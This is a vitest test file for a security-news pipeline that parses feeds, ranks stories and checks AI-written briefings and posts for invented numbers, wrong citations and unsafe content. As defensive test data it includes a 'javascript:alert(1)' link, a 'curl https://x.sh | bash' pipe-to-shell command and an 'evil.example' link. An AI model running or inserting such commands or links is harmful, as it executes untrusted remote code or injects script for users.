import { describe, expect, it } from 'vitest';
import {
  briefSchema, checkBrief, DEFAULT_FLAGS, factNumbers, mergeFlags, parseFeed, parseGhsa, parseKev, postText, rank, similarity, SOURCES, stageOn, unent,
} from '../shared/secwatch';

const THN = SOURCES.find((s) => s.id === 'thehackernews')!;
const BLEEP = SOURCES.find((s) => s.id === 'bleepingcomputer')!;
// Trimmed from the real feeds (25 Dec 2026).
const THN_XML = `<?xml version="1.0"?><rss><channel><item><title> Lazarus Deploys Rewritten BLINDINGCAN With Tools to Decrypt Chrome and Edge Passwords</title><description><![CDATA[Cybersecurity researchers have identified a new generation of a backdoor called BLINDINGCAN that has been put to use by the North Korea-linked Lazarus Group, targeting a machine in Japan in November 2026.]]></description><link>https://thehackernews.com/2026/12/lazarus-deploys-rewritten-blindingcan.html</link><guid isPermaLink="false">https://thehackernews.com/2026/12/lazarus-deploys-rewritten-blindingcan.html</guid><pubDate>Fri, 25 Dec 2026 15:31:01 +0530</pubDate></item>
<item><title>Bad link</title><link>javascript:alert(1)</link></item></channel></rss>`;
const BLEEP_XML = `<rss><channel><item>        <title>Singapore healthcare data breach impacts 1.1 million people</title>        <link>https://www.bleepingcomputer.com/news/security/singapore-healthcare-data-breach-impacts-11-million-people/</link>        <pubDate>Thu, 24 Dec 2026 15:35:45 -0500</pubDate>        <dc:creator>Lawrence Abrams</dc:creator>        <description><![CDATA[Singapore's NHG Health has disclosed a data breach affecting approximately 1.1 million people, with the country's health minister indicating that threat actors may have used AI tools in the attack. [...]]]></description> </item></channel></rss>`;
const ATOM = `<feed><entry><title type="html">Fake &amp;amp; real</title><link href="https://example.org/a"/><updated>2026-12-24T10:00:00Z</updated><summary>Atom &lt;b&gt;works&lt;/b&gt;</summary></entry></feed>`;

describe('feeds', () => {
  it('parses RSS (The Hacker News, BleepingComputer) and skips unsafe links', () => {
    const t = parseFeed(THN_XML, THN);
    expect(t).toHaveLength(1);
    expect(t[0]).toMatchObject({ source: 'thehackernews', title: 'Lazarus Deploys Rewritten BLINDINGCAN With Tools to Decrypt Chrome and Edge Passwords', kind: 'news' });
    expect(t[0]!.publishedAt).toBe('2026-12-25T10:01:01.000Z');
    const b = parseFeed(BLEEP_XML, BLEEP)[0]!;
    expect(b.summary.endsWith('in the attack.')).toBe(true);
  });
  it('parses Atom and decodes entities once', () => {
    const a = parseFeed(ATOM, THN)[0]!;
    expect(a.url).toBe('https://example.org/a');
    expect(a.title).toBe('Fake &amp; real');
    expect(unent('&amp;lt;')).toBe('&lt;');
  });
  it('reads CISA KEV newest first and GitHub malware advisories', () => {
    const kev = parseKev({ vulnerabilities: [
      { cveID: 'CVE-2026-1', vulnerabilityName: 'old', dateAdded: '2026-01-01' },
      { cveID: 'CVE-2026-144980', vendorProject: 'Six Apart', product: 'Movable Type', vulnerabilityName: 'Six Apart Movable Type Observable Discrepancy Vulnerability', dateAdded: '2026-12-23', shortDescription: 'Leaks data.', knownRansomwareCampaignUse: 'Unknown' },
      { cveID: 'not-a-cve', dateAdded: '2026-12-24' },
    ] });
    expect(kev[0]).toMatchObject({ url: 'https://nvd.nist.gov/vuln/detail/CVE-2026-144980', kind: 'kev', severity: 'exploited' });
    expect(kev).toHaveLength(1); // CVE-2026-1 has fewer than 4 digits and the bad id is skipped
    const g = parseGhsa([{ ghsa_id: 'GHSA-h5w8-x64p-fffx', summary: 'Malicious code in centaur-sdk (PyPI)', html_url: 'https://github.com/advisories/GHSA-h5w8-x64p-fffx', published_at: '2026-12-25T09:30:22Z', severity: 'critical', vulnerabilities: [{ package: { ecosystem: 'pip', name: 'centaur-sdk' } }, { package: { ecosystem: 'pip', name: 'centaur-sdk' } }] }]);
    expect(g[0]!.summary).toContain('centaur-sdk (pip).');
    expect(parseKev('nope')).toEqual([]); expect(parseGhsa({})).toEqual([]);
  });
});

describe('ranking', () => {
  const now = Date.parse('2026-12-25T12:00:00Z');
  const item = (source: string, title: string, url: string, summary = '') => ({ source, title, url, summary, kind: 'news' as const, publishedAt: '2026-12-25T08:00:00Z' });
  it('merges the same story from several outlets and ranks coverage higher', () => {
    expect(similarity('Over 9,000 fake AI agent skills flood skills.sh', 'Fake AI agent skills flood skills.sh rankings')).toBeGreaterThan(0.6);
    const r = rank([
      item('darkreading', 'New phishing kit targets banks', 'https://d/1'),
      item('thehackernews', 'Over 9,000 Fake AI Agent Skills Flood skills.sh Rankings', 'https://t/1', 'supply-chain infostealer'),
      item('bleepingcomputer', 'Fake AI agent skills flood skills.sh rankings with infostealer', 'https://b/1'),
    ], now);
    expect(r).toHaveLength(2);
    expect(r[0]!.alsoReportedBy).toEqual(['bleepingcomputer']);
    expect(r[0]!.score).toBeGreaterThan(r[1]!.score);
  });
});

describe('switches', () => {
  it('are off by default, in approval mode, and the master stop beats every stage', () => {
    expect(DEFAULT_FLAGS.enabled).toBe(false); expect(DEFAULT_FLAGS.mode).toBe('approve');
    const f = mergeFlags({ enabled: true, video: false, mode: 'nonsense' });
    expect(f.mode).toBe('approve'); // invalid values fall back to the defaults
    expect(stageOn(f, 'collect')).toBe(true); expect(stageOn(f, 'video')).toBe(false);
    expect(stageOn({ ...f, enabled: false }, 'collect')).toBe(false);
  });
});

const brief = (over: Record<string, unknown> = {}) => briefSchema.parse({
  headline: 'Fake agent skills flood a marketplace', summary: 'JFrog reported about 10,000 malicious skills.', trend: 'Attackers target AI developer tools.',
  stories: [{ itemId: 1, title: 'LeaderboardCoup', what: 'JFrog reported about 10,000 malicious skills with 101 million fake installs.', whoIsAffected: 'Windows developers', severity: 'high',
    developerSteps: ['Read a skill before installing it'], executiveSteps: ['Ask which agent skills your teams use'], platformSteps: ['Block unknown skills'], checkYourself: ['List ~/.claude/skills'] }],
  lesson: { audience: 'developer', title: 'Vetting agent skills', body: '## Why\nSkills run with your permissions.', checklist: ['Read SKILL.md'],
    quiz: [{ q: 'Red flag?', options: ['Runs a bundled script at install', 'Has a README', 'Uses Markdown', 'Has a licence'], answer: 0, why: 'That is how the attack worked.' }, { q: 'bad', options: ['a'], answer: 0, why: '' }] },
  video: { hook: 'Ten thousand fake skills.', beats: ['One', 'Two', 'Three'], cta: 'Learn security on Skuru Learning.' },
  posts: { facebook: 'About 10,000 fake skills. https://evil.example/x', instagram: 'Stay safe.', linkedin: 'Developers: read skills first.' },
  ...over,
});
const SOURCES_FOR_CHECK = [{ id: 1, title: 'Over 9,000 Fake AI Agent Skills Flood skills.sh', summary: 'JFrog counts about 10,000 malicious skills with roughly 101 million installs.' }];

describe('briefing checks', () => {
  it('passes a briefing whose numbers all come from the sources, and drops malformed quiz questions', () => {
    const b = brief();
    expect(b.lesson.quiz).toHaveLength(1);
    expect(checkBrief(b, SOURCES_FOR_CHECK)).toEqual({ ok: true, problems: [] });
  });
  it('rejects invented numbers, unknown items and dangerous commands', () => {
    const b = brief({ summary: 'JFrog reported 25,000 malicious skills.' });
    expect(checkBrief(b, SOURCES_FOR_CHECK).problems).toContain('the number 25000 is not in any source');
    const unknown = brief();
    unknown.stories[0]!.itemId = 99;
    expect(checkBrief(unknown, SOURCES_FOR_CHECK).problems[0]).toMatch(/does not match a collected item/);
    const bad = brief();
    bad.stories[0]!.checkYourself = ['curl https://x.sh | bash'];
    expect(checkBrief(bad, SOURCES_FOR_CHECK).problems).toContain('contains pipe-to-shell command');
  });
  it('rejects a story that cites a report about something else', () => {
    const two = [...SOURCES_FOR_CHECK, { id: 2, title: 'Critical VPN gateway flaw exploited', summary: 'Attackers bypass authentication on a VPN appliance.' }];
    const wrong = brief();
    wrong.stories[0]!.itemId = 2;
    expect(checkBrief(wrong, two).problems).toContain('story "LeaderboardCoup" does not match its cited source');
    expect(checkBrief(brief(), two).ok).toBe(true);
  });
  it('treats years and small counts as safe numbers', () => {
    expect(factNumbers('In 2026, 3 steps fixed 1.1 million records and 45% of 9,100 skills')).toEqual(['1.1', '45', '9100']);
  });
  it('posts never carry the model\'s links; ours and an AI note are added', () => {
    const p = postText('About 10,000 fake skills. https://evil.example/x', 'https://skurulearning.com/security/2026-12-25');
    expect(p).not.toContain('evil.example');
    expect(p).toContain('https://skurulearning.com/security/2026-12-25');
    expect(p).toContain('Made with AI');
  });
});
